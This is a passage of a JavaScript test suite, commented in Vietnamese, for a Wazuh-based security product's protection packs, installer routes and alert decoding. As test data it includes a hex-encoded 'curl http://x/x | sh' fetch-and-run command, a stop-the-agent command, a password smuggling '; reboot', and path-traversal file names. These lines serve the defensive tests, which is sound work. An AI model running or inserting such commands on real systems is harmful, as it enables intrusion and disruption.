});

// ---------- Gói bảo vệ (trang Bảo vệ hệ thống) ----------
test('gói bảo vệ: "đã cài" CHỈ khi máy gửi tín hiệu xác nhận; vào nhóm mà chưa có tín hiệu = chờ; lọc theo hệ điều hành; nhận ra cấu hình sửa tay', () => {
  const PK = require('../../vncybereye/server/packs.js');
  const ag = (id, platform, group) => ({ id, name: 'M' + id, status: 'active', os: { name: platform, platform }, group });
  const agents = [ag('001', 'ubuntu', ['default', 'may-chu-linux']), ag('002', 'ubuntu', ['default', 'may-chu-linux', 'may-chu-web']), ag('003', 'windows', ['default']), ag('004', 'centos', ['default'])];
  const seen = PK.parseSignals({ aggregations: { a: { buckets: [
    { key: '002', 'may-chu-linux__i': { doc_count: 1, t: { value: 1765700000000 } }, 'may-chu-linux__a': { doc_count: 4, t: { value: 1765700100000 } },
      'may-chu-web__i': { doc_count: 0, t: { value: null } }, 'may-chu-web__a': { doc_count: 0, t: { value: null } } },
    { key: '004', 'may-chu-linux__i': { doc_count: 1, t: { value: 1765700000000 } }, 'may-chu-linux__a': { doc_count: 0, t: { value: null } } }] } } });
  const cov = PK.coverage({ agents, groups: new Set(['default', 'may-chu-linux', 'may-chu-web']), cfg: { 'may-chu-linux': PK.conf('may-chu-linux'), 'may-chu-web': '<agent_config>\n  <!-- Shared agent configuration here -->\n</agent_config>' }, seen });
  const row = (id) => cov.rows.find(r => r.id === id).cells;
  assert.equal(row('001')['may-chu-linux'].state, 'cho-may', 'vào nhóm nhưng chưa có tín hiệu → chờ, không phải "đã cài"');
  assert.deepEqual([row('002')['may-chu-linux'].state, row('002')['may-chu-linux'].n], ['da-cai', 4]);
  assert.equal(row('002')['may-chu-web'].state, 'cho-may');
  assert.equal(row('003')['may-chu-linux'].state, 'khong-hop', 'máy Windows không hợp gói Linux');
  assert.equal(row('003')['ai-tren-may'].state, 'nen', 'gói AI hợp mọi hệ điều hành');
  assert.equal(row('004')['may-chu-linux'].state, 'ngoai-nhom', 'có tín hiệu nhưng chưa vào nhóm');
  assert.deepEqual(cov.summary, { agents: 4, protected: 1, waiting: 2 });
  const pk = (id) => cov.packs.find(p => p.id === id);
  assert.deepEqual([pk('may-chu-linux').state, pk('may-chu-linux').members, pk('may-chu-linux').confirmed], ['dung', ['001', '002'], 1]);
  assert.equal(pk('may-chu-web').state, 'chua-bat', 'agent.conf mặc định của nhóm mới = chưa bật');
  assert.equal(PK.coverage({ agents, groups: new Set(['may-chu-web']), cfg: { 'may-chu-web': '<agent_config><localfile/></agent_config>' }, seen: {} }).packs.find(p => p.id === 'may-chu-web').state, 'khac');
  assert.ok(PK.same(PK.conf('may-chu-web').replace(/\n/g, '\r\n') + '\n\n', PK.conf('may-chu-web')), 'khác xuống dòng / khoảng trắng cuối không tính là sửa');
  assert.ok(PK.CATALOG.filter(p => !p.ready).every(p => !p.conf && !p.confirm), 'gói "Sắp có" không hứa cấu hình / tín hiệu');
  // truy vấn tín hiệu: chỉ các nhóm luật của gói, 30 ngày, tách xác nhận khỏi cảnh báo
  const q = PK.signalQuery(30);
  assert.deepEqual(q.query.bool.filter[1].terms['rule.groups'], ['linux_server_pack', 'web_server_pack', 'cybereye_aiguard', 'windows_pc_pack']);
  assert.deepEqual(q.aggs.a.aggs['ai-tren-may__i'].filter, { terms: { 'rule.groups': ['cybereye_aiguard'] } }, 'AI: mọi sự kiện (kể cả tên nhóm cũ) chứng minh đang chạy');
  assert.deepEqual(q.aggs.a.aggs['may-chu-web__a'].filter.bool.must_not, [{ term: { 'rule.id': '100791' } }]);
  const stored = PK.conf('may-chu-web').split('\n').map(l => '  ' + l).join('\n');   // Wazuh 4.14.11 lưu lại sau khi thụt lề mọi dòng
  assert.ok(PK.same(stored, PK.conf('may-chu-web')), 'bản Wazuh thụt lề lại vẫn là đúng bản gói');
});

test('gói Thiết bị mạng: không có nhóm / cột theo máy; danh sách thiết bị CHỈ từ nguồn syslog (location là IP); đọc bộ nhận syslog', () => {
  const PK = require('../../vncybereye/server/packs.js');
  const p = PK.get('thiet-bi-mang');
  assert.ok(p.ready && !p.group && !p.conf && p.host === 'syslog');
  assert.ok(!PK.agentPacks().some(x => x.id === 'thiet-bi-mang'), 'không là cột trong bảng độ phủ theo máy');
  const cov = PK.coverage({ agents: [{ id: '001', name: 'a', status: 'active', os: { platform: 'ubuntu' }, group: ['default'] }], groups: new Set(['default']), cfg: {}, seen: {} });
  assert.ok(!('thiet-bi-mang' in cov.rows[0].cells));
  assert.equal(cov.packs.find(x => x.id === 'thiet-bi-mang').state, undefined);
  assert.ok(!PK.signalQuery(30).query.bool.filter[1].terms['rule.groups'].includes('network_device_pack'));
  const q = PK.deviceQuery(30), f = q.query.bool.filter;
  assert.deepEqual(f[1], { term: { 'agent.id': '000' } }, 'chỉ sự kiện máy chủ tự nhận (syslog), không phải của agent');
  const re = new RegExp('^(?:' + f[2].regexp.location + ')$');   // regexp của OpenSearch luôn khớp TOÀN chuỗi
  assert.ok(re.test('192.168.1.1') && !re.test('/var/log/syslog') && !re.test('(web01) any->/var/log/x') && !re.test('wazuh-monitord'));
  assert.deepEqual(q.aggs.d.aggs.test.filter, { term: { 'rule.id': '100793' } });
  const rules = fs.readFileSync(path.join(__dirname, '../../wazuh/vncybereye_packs_rules.xml'), 'utf8');
  assert.match(rules, /<rule id="100793"[\s\S]*?<match>vncybereye-test<\/match>/, 'dòng thử trên trang khớp luật xác nhận');
  assert.match(fs.readFileSync(path.join(__dirname, '../../vncybereye/public/app.js'), 'utf8'), /const DEV_TEST = 'vncybereye-test'/);
  const b = (key, o) => Object.assign({ key, doc_count: 5, last: { value: 1765700000000 }, test: { doc_count: 0, t: { value: null } }, high: { doc_count: 0 }, dec: { buckets: [] }, host: { buckets: [] } }, o);
  const dv = PK.parseDevices({ aggregations: { d: { buckets: [
    b('10.0.0.1', { last: { value: 1765600000000 }, dec: { buckets: [{ key: 'cisco-ios' }] }, host: { buckets: [{ key: 'sw-core' }] }, high: { doc_count: 2 } }),
    b('10.0.0.2', { test: { doc_count: 1, t: { value: 1765700000000 } }, dec: { buckets: [{ key: 'fortigate-firewall-v5' }] } }),
    b('/var/log/x')] } } });
  assert.deepEqual(dv.map(x => [x.ip, x.name, x.vendor, x.high, !!x.tested]), [['10.0.0.2', null, 'FortiGate', 0, true], ['10.0.0.1', 'sw-core', 'Cisco IOS', 2, false]], 'mới nhất trước; bỏ nguồn không phải IP');
  assert.equal(PK.vendorOf('lạ'), null);
  assert.deepEqual(PK.syslogReceiver([{ connection: 'secure', port: '1514' }, { connection: 'syslog', port: '514', protocol: ['udp'], 'allowed-ips': ['192.168.1.0/24', '10.0.0.1'] }]),
    { on: true, port: '514', protocol: 'udp', allowed: ['192.168.1.0/24', '10.0.0.1'] });
  assert.deepEqual(PK.syslogReceiver({ connection: 'syslog', port: 514, protocol: 'UDP', 'allowed-ips': '10.0.0.0/8' }).allowed, ['10.0.0.0/8']);
  assert.deepEqual(PK.syslogReceiver([{ connection: 'secure' }]), { on: false });
  assert.deepEqual(PK.syslogReceiver(undefined), { on: false });
});

test('gói bảo vệ: tệp gói khớp luật — agent.conf hợp lệ, đọc đúng nhật ký auditd; script tạo đúng khoá vce_* mà luật dùng; không gửi nội dung tệp bí mật', () => {
  const PK = require('../../vncybereye/server/packs.js');
  const rules = fs.readFileSync(path.join(__dirname, '../../wazuh/vncybereye_packs_rules.xml'), 'utf8'), sh = PK.script();
  const keysInRules = new Set([...rules.matchAll(/\^(vce_\w+)\$/g)].map(m => m[1]));
  const keysInScript = new Set([...sh.matchAll(/(?:-k |\b)(vce_[a-z]+)\b/g)].map(m => m[1]));
  assert.deepEqual([...keysInRules].sort(), [...keysInScript].sort(), 'mọi khoá auditd trong luật đều do script tạo, và ngược lại');
  for (const id of ['may-chu-linux', 'may-chu-web']) {
    const c = PK.conf(id);
    assert.match(c, /<log_format>audit<\/log_format>\s*<location>\/var\/log\/audit\/audit\.log<\/location>/, id + ' đọc nhật ký auditd');
    assert.equal((c.match(/<agent_config/g) || []).length, (c.match(/<\/agent_config>/g) || []).length);
    assert.doesNotMatch(c.replace(/<!--[\s\S]*?-->/g, ''), /\(\?i\)|\([^)]*\|/, id + ': nodiff/ignore kiểu sregex không có (?i) hay nhóm (a|b)');
  }
  assert.match(PK.conf('may-chu-linux'), /<nodiff type="sregex">\^\/etc\/ssh\/ssh_host_\\S\+_key\$<\/nodiff>/, 'không gửi nội dung khoá riêng SSH');
  assert.doesNotMatch(PK.conf('may-chu-linux'), /report_changes="yes">[^<]*\/etc\/shadow/, 'không gửi nội dung /etc/shadow');
  assert.match(PK.conf('may-chu-web'), /<nodiff type="sregex">[^<]*wp-config\.php\$/, 'không gửi nội dung tệp cấu hình chứa mật khẩu CSDL');
  // xác nhận cài: thành công qua auditctl -m (cần root), lỗi qua logger; định dạng khớp luật 100790–100792
  assert.match(sh, /auditctl -m "vncybereye-pack pack=\$p version=\$VER result=ok/);
  assert.match(sh, /logger -t vncybereye-pack "pack=\$1 version=\$VER result=loi why=\$3"/);
  assert.match(rules, /vncybereye-pack pack=may-chu-linux version=\\d\+ result=ok/);
  execFileSync('sh', ['-n', path.join(__dirname, '../../vncybereye/packs/host-setup.sh')]);   // cú pháp POSIX sh
});

test('gói Máy tính Windows: agent.conf đọc đúng kênh + thư mục mà luật dùng; script bật đúng chính sách; xác nhận khớp luật 100770; không gửi nội dung tài liệu', () => {
  const PK = require('../../vncybereye/server/packs.js');
  const c = PK.conf('may-tinh-windows'), ps = PK.winScript();
  const rules = fs.readFileSync(path.join(__dirname, '../../wazuh/vncybereye_packs_rules.xml'), 'utf8');
  assert.match(c, /^<agent_config os="Windows">/m, 'chỉ áp cho máy Windows (máy Linux lỡ vào nhóm không nhận)');
  assert.match(c, /<location>Microsoft-Windows-PowerShell\/Operational<\/location>\s*<log_format>eventchannel<\/log_format>\s*<query>Event\/System\[EventID=4104\]<\/query>/);
  for (const id of [1116, 5001, 5007, 5010, 5012]) assert.match(c, new RegExp(`Windows Defender/Operational[\\s\\S]*EventID=${id}\\b`), 'kênh Defender có sự kiện ' + id);
  for (const d of ['Documents', 'Desktop', 'Pictures', 'Downloads']) assert.match(c, new RegExp(`C:\\\\Users\\\\\\*\\\\${d}`), 'theo dõi ' + d);
  assert.match(c, /Start Menu\\Programs\\Startup/);
  assert.ok([...c.matchAll(/<directories ([^>]*)>/g)].every(m => /report_changes="no"/.test(m[1])), 'không gửi nội dung tài liệu người dùng');
  assert.match(rules, /\(\?:documents\|desktop\|pictures\|downloads\)/, 'luật mã độc tống tiền khớp đúng các thư mục được theo dõi');
  assert.doesNotMatch(c.replace(/<!--[\s\S]*?-->/g, ''), /\(\?i\)|\([^)]*\|/, 'ignore kiểu sregex không có (?i) hay nhóm (a|b)');
  // xác nhận: eventcreate nguồn VNCyberEye vào Application, định dạng khớp luật 100770 / 100771
  assert.match(ps, /eventcreate\.exe \/T .* \/L APPLICATION \/SO VNCyberEye/);
  assert.match(ps, /"vncybereye-pack pack=\$PACK version=\$VER result=ok"/); assert.match(ps, /\$PACK = 'may-tinh-windows'/);
  assert.match(rules, /<field name="win.system.providerName">\^VNCyberEye\$<\/field>\s*<field name="win.system.message" type="pcre2">vncybereye-pack pack=may-tinh-windows version=\\d\+ result=ok/);
  // chính sách ghi nhận theo GUID (đúng với Windows tiếng Việt / tiếng Anh); có đủ hạng mục mà luật cần
  for (const g of ['0CCE9215', '0CCE9217', '0CCE9235', '0CCE9237', '0CCE9227', '0CCE9248']) assert.match(ps, new RegExp(`\\{${g}-69AE-11D9-BED3-505054503030\\}`), 'auditpol ' + g);
  assert.match(ps, /ScriptBlockLogging[\s\S]*EnableScriptBlockLogging -Value 1/);
  // tệp .cmd chạy script bằng scriptblock (giữ UTF-8 tiếng Việt), sau khi kiểm SHA-256
  const app = fs.readFileSync(path.join(__dirname, '../../vncybereye/public/app.js'), 'utf8');
  assert.match(app, /tai\/host-setup-windows\.ps1[\s\S]{0,400}Get-FileHash \$ps1 -Algorithm SHA256\)\.Hash\.ToLower\(\) -ne \$SETUP_SHA[\s\S]{0,300}\[scriptblock\]::Create\(\[IO\.File\]::ReadAllText\(\$ps1, \[Text\.Encoding\]::UTF8\)\)/);
});

test('gói bảo vệ (route): chỉ quản trị viên; gói không có / "Sắp có" bị từ chối; gói AI không cho ghi cấu hình nhóm ở đây', async () => {
  const v = setup(VIEWER, { wazuh: cfgWazuh() });
  assert.equal((await v.call('POST', '/api/vncybereye/pack', { body: { id: 'may-chu-web', agents: ['005'] } })).status, 403);
  const a = setup(ADMIN, { wazuh: cfgWazuh() });
  for (const id of ['khong-co', 'may-tinh-macos', '../may-chu-web', 'thiet-bi-mang'])
    assert.equal((await a.call('POST', '/api/vncybereye/pack', { body: { id, agents: ['005'] } })).status, 400, id);
  assert.equal((await a.call('POST', '/api/vncybereye/pack', { body: { id: 'ai-tren-may' } })).status, 400, 'gói AI: cấu hình ở trang Chính sách AI');
  assert.equal(a.calls.wz.length, 0, 'bị từ chối thì không gọi Wazuh');
  const r = await a.call('POST', '/api/vncybereye/pack', { body: { id: 'ai-tren-may', agents: ['005'] } });
  assert.equal(r.status, 200);
  assert.deepEqual(a.calls.wz.filter(c => c.method !== 'GET').map(c => [c.method, c.path, c.params.group_id]), [['PUT', '/agents/group', 'ai-guard']], 'gói AI: chỉ thêm máy vào nhóm ai-guard');
});

test('chi tiết cảnh báo auditd: đủ câu lệnh (giải hex của auditd đúng lúc), auid "không có", euid root; hướng dẫn xử lý riêng cho cảnh báo gói', () => {
  const ex = (o) => VI.value('data.audit.execve', o);
  assert.equal(ex({ argc: '3', a0: 'systemctl', a1: 'stop', a2: 'wazuh-agent' }), 'systemctl stop wazuh-agent');
  assert.equal(ex({ argc: '3', a0: 'sh', a1: '-c', a2: '6375726C20687474703A2F2F782F78207C207368' }), 'sh -c curl http://x/x | sh (giải mã)');
  assert.equal(ex({ a0: 'kill', a1: '12345678', a2: 'DEADBEEF', a3: '41424344' }), 'kill 12345678 DEADBEEF 41424344', 'đối số thường giống hex: giữ nguyên');
  assert.equal(ex({ a0: 'touch', a1: '48E1BB932073C6A120C491E1BB8F2E747874' }), 'touch Hồ sơ đỏ.txt (giải mã)', 'tên tệp tiếng Việt có dấu cách');
  assert.equal(ex({ a10: 'k', a2: 'c', a0: 'a', a1: 'b' }), 'a b c k', 'đúng thứ tự a0…a10');
  assert.equal(VI.value('data.audit.auid', '4294967295'), 'không có (dịch vụ hệ thống, chưa đăng nhập)');
  const pb = (groups, level = 12) => VI.playbook({ rule: { id: '1', level, groups, description: '' } }).title;
  assert.match(pb(['ossec', 'syscheck', 'syscheck_entry_added', 'web_server_pack', 'webshell']), /webshell/, 'webshell trước mẫu "file bị thay đổi" chung');
  assert.match(pb(['web_server_pack', 'web_exec', 'attack']), /webshell/, 'máy chủ web chạy lệnh dò thông tin');
  assert.match(pb(['linux_server_pack', 'defense_evasion']), /tắt bảo vệ/);
  assert.match(pb(['web_server_pack', 'web_login', 'authentication_failures', 'attack'], 10), /dò mật khẩu/);
  assert.doesNotMatch(pb(['web_server_pack', 'web_exec'], 5), /webshell/, 'máy chủ web gọi sendmail (mức 5) không bị gán là webshell');
});

// ---------- Thêm máy: bộ cài agent cho mạng nội bộ, mật khẩu đăng ký ----------
test('bộ cài agent: chỉ route tải tệp không cần đăng nhập, chỉ phát tệp trong danh mục, mật khẩu đăng ký chỉ quản trị viên thấy', async () => {
  const crypto = require('node:crypto'), os = require('node:os');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vce-pkg-'));
  const msi = Buffer.from('bo cai msi thu');
  fs.writeFileSync(path.join(dir, 'wazuh-agent-4.14.11-1.msi'), msi);
  fs.writeFileSync(path.join(dir, 'bi-mat.txt'), 'không được phát');   // có trong thư mục nhưng KHÔNG có trong danh mục
  const man = JSON.stringify({ version: '4.14.11', files: { 'wazuh-agent-4.14.11-1.msi': { sha256: crypto.createHash('sha256').update(msi).digest('hex'), size: msi.length, os: 'windows', arch: 'amd64' } } });
  fs.writeFileSync(path.join(dir, 'manifest.json'), man);
  const old = [process.env.VCE_AGENT_PKG_DIR, process.env.AGENT_ENROLL_PASSWORD];
  process.env.VCE_AGENT_PKG_DIR = dir; process.env.AGENT_ENROLL_PASSWORD = 'MatKhauThu12345';
  try {
    const a = setup(ADMIN);
    const open = a.routes.filter(r => r.options && r.options.authRequired === false).map(r => r.path);
    assert.deepEqual(open, ['/api/vncybereye/tai/{name}'], 'chỉ route tải bộ cài không cần đăng nhập');
    const tai = a.routes.find(r => r.path === '/api/vncybereye/tai/{name}');
    assert.deepEqual(tai.validate.params.p.name.o, { maxLength: 80 });
    const get = (name) => tai.h(a.ctx, { params: { name }, headers: {} }, M.res);
    const read = (st) => new Promise((ok, no) => { const c = []; st.on('data', x => c.push(x)); st.on('end', () => ok(Buffer.concat(c))); st.on('error', no); });
    const r = await get('wazuh-agent-4.14.11-1.msi');
    assert.equal(r.status, 200); assert.equal(r.headers['content-type'], 'application/octet-stream'); assert.equal(r.headers['x-content-type-options'], 'nosniff');
    assert.deepEqual(await read(r.body), msi);
    assert.equal((await read((await get('manifest.json')).body)).toString(), man);
    assert.deepEqual(await read((await get('agent-linux.sh')).body), fs.readFileSync(path.join(__dirname, '../../vncybereye/packs/agent-linux.sh')));
    for (const bad of ['bi-mat.txt', '../server/api.js', '..', '.env', 'manifest.json/../x', 'packs.js', 'index.js', ''])
      assert.equal((await get(bad)).status, 404, bad);
    const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');
    const e = (await a.call('GET', '/api/vncybereye/enroll')).body;
    assert.equal(e.pass, 'MatKhauThu12345'); assert.equal(e.passSet, true);
    assert.equal(e.pkgs.ready, true); assert.equal(e.pkgs.version, '4.14.11'); assert.equal(e.pkgs.manifest, sha(man));
    assert.equal(e.pkgs.scripts['agent-linux.sh'], sha(fs.readFileSync(path.join(__dirname, '../../vncybereye/packs/agent-linux.sh'))));
    assert.equal(e.pkgs.scripts['host-setup.sh'], sha(fs.readFileSync(path.join(__dirname, '../../vncybereye/packs/host-setup.sh'))));
    assert.deepEqual(e.packs.map(p => [p.id, p.os]), [['may-chu-linux', 'linux'], ['may-chu-web', 'linux'], ['may-tinh-windows', 'windows']]);
    assert.equal(e.pkgs.scripts['host-setup-windows.ps1'], sha(fs.readFileSync(path.join(__dirname, '../../vncybereye/packs/host-setup-windows.ps1'))));
    const v = (await setup(VIEWER).call('GET', '/api/vncybereye/enroll')).body;
    assert.equal(v.pass, null, 'tài khoản chỉ xem không nhận mật khẩu'); assert.equal(v.passSet, true);
    process.env.AGENT_ENROLL_PASSWORD = "x' ; reboot";   // mật khẩu có ký tự lạ: không đưa vào lệnh
    assert.equal((await setup(ADMIN).call('GET', '/api/vncybereye/enroll')).body.pass, null);
  } finally {
    if (old[0] === undefined) delete process.env.VCE_AGENT_PKG_DIR; else process.env.VCE_AGENT_PKG_DIR = old[0];
    if (old[1] === undefined) delete process.env.AGENT_ENROLL_PASSWORD; else process.env.AGENT_ENROLL_PASSWORD = old[1];
  }
});

test('script cài agent Linux: cú pháp sh và bash, mọi tệp tải về đều kiểm SHA-256, không dùng biến đặc biệt của bash, không cần Internet', () => {
  const f = path.join(__dirname, '../../vncybereye/packs/agent-linux.sh'), s = fs.readFileSync(f, 'utf8');
  execFileSync('sh', ['-n', f]); execFileSync('bash', ['-n', f]);
  assert.doesNotMatch(s, /\bGROUPS=|\$GROUPS\b/, 'GROUPS là biến đặc biệt của bash (/bin/sh trên RHEL/Rocky)');
  assert.doesNotMatch(s, /\$\(hostname\)/, 'máy tối giản không có lệnh hostname');
  assert.doesNotMatch(s, /packages\.wazuh\.com/);
  assert.equal((s.match(/\bget "\$1"/g) || []).length, 1, 'chỉ hàm fetch (tải + kiểm SHA-256) gọi get');
  assert.match(s, /fetch manifest\.json "\$MAN"/); assert.match(s, /fetch "\$F" "\$FSHA"/); assert.match(s, /fetch host-setup\.sh "\$SETUP"/);
  assert.match(s, /unset WAZUH_REGISTRATION_PASSWORD/);
});
